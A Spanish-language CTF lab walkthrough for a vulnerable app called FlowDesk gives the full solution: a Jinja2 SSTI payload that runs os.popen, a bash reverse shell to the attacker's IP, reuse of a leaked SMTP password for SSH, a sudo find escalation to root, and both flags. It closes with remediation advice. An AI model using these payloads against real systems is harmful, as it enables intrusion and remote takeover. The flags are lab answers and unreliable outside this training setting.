# 🔓 WALKTHROUGH — FlowDesk  (SPOILER TOTAL)

> No lo abras si quieres resolver el lab a ciegas. Aquí está la solución
> completa, verificada de principio a fin.

En los comandos, `TARGET` = IP del contenedor víctima y `KALI` = IP de tu Kali
(ver `KALI-SETUP.md`).

---

## Fase 1 — Reconocimiento
```bash
nmap -sC -sV -p- TARGET
```
Puertos esperados:
- `22/tcp` OpenSSH
- `80/tcp` nginx (web FlowDesk)
- `443/tcp` nginx (HTTPS, cert autofirmado)

```bash
curl -s http://TARGET/robots.txt
# Disallow: /profile   /card   /api/   <- rutas interesantes
```

## Fase 2 — Enumeración
1. Abre `http://TARGET/`, regístrate en `/register`.
2. Explora `/tasks`, `/team`, `/profile`.
3. XSS/HTML injection en los campos → **no** funciona (Jinja autoescapa). Descartado.
4. En `/profile` existe **Share Card (beta)** → `/card`, que renderiza tu perfil.

## Fase 3 — SSTI → RCE
PoC (en el campo *Biografía* del perfil, luego abre `/card`):
```
{{7*7}}
```
Si la tarjeta muestra **49** → SSTI en Jinja2 confirmada.

Payload de RCE (mételo en *Biografía* y recarga `/card`):
```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```
Devuelve `uid=1000(flowdesk_svc)…`. Ejecución remota de comandos conseguida.

## Fase 4 — Reverse shell
En **Kali**:
```bash
nc -lvnp 4444
```
Payload en *Biografía* (recarga `/card` para dispararlo). Ejecuta en el server:
```jinja
{{ cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/KALI/4444 0>&1"').read() }}
```
> Si al enviarlo por el formulario/URL se rompe, URL-encodea el valor
> (Burp → Decoder → Encode as URL) y mándalo con Burp Repeater.

Estabiliza la shell:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```
Ya eres `flowdesk_svc`.

## Fase 5 — Movimiento lateral
```bash
cat /opt/flowdesk/shared/notifier.env
#   SMTP_USER=m.keller
#   SMTP_PASSWORD=N0tify!Mailer-24     <- credencial reutilizada
```
Credencial reutilizada como contraseña del sistema. Entra como `m.keller`
(desde Kali, usando el SSH del nmap):
```bash
ssh m.keller@TARGET          # password: N0tify!Mailer-24
#   (o, desde la reverse shell:  su m.keller )
cat ~/user.txt
#   FD{7a1c9e34b8d2f061}        <- FLAG DE USUARIO 🏁
```

## Fase 6 — Escalada a root
```bash
sudo -l
#   (root) NOPASSWD: /usr/bin/find
```
`find` en GTFOBins (sudo) → shell de root:
```bash
sudo find . -maxdepth 0 -exec /bin/sh \; -quit
# ahora:
whoami            # root
cat /root/root.txt
#   FD{e05b2f9c4417a8dd}        <- FLAG DE ROOT 🏁
```

---

## Resumen de la cadena
`nmap` → SSTI en Share Card → RCE (`flowdesk_svc`) → reverse shell →
creds en `notifier.env` → SSH como `m.keller` (user.txt) →
`sudo find` (GTFOBins) → **root** (root.txt).

## Remediación (lo que va en tu writeup)
- **SSTI:** nunca construir plantillas concatenando entrada del usuario; tratar
  los datos como *contexto*, no como plantilla. No usar `render_template_string`
  sobre datos controlables. Sandbox del motor / validación estricta.
- **RCE:** ejecutar la app con el mínimo privilegio (ya lo hace) y aislarla.
- **Credenciales en claro:** fuera de rutas compartidas y legibles; usar un
  gestor de secretos; **no reutilizar** la contraseña SMTP como login del sistema.
- **Permisos de fichero:** `notifier.env` nunca debería ser `644`.
- **sudo:** `NOPASSWD` sobre binarios tipo `find`/`tar`/`awk` = root instantáneo
  (GTFOBins). Principio de mínimo privilegio en `sudoers`.
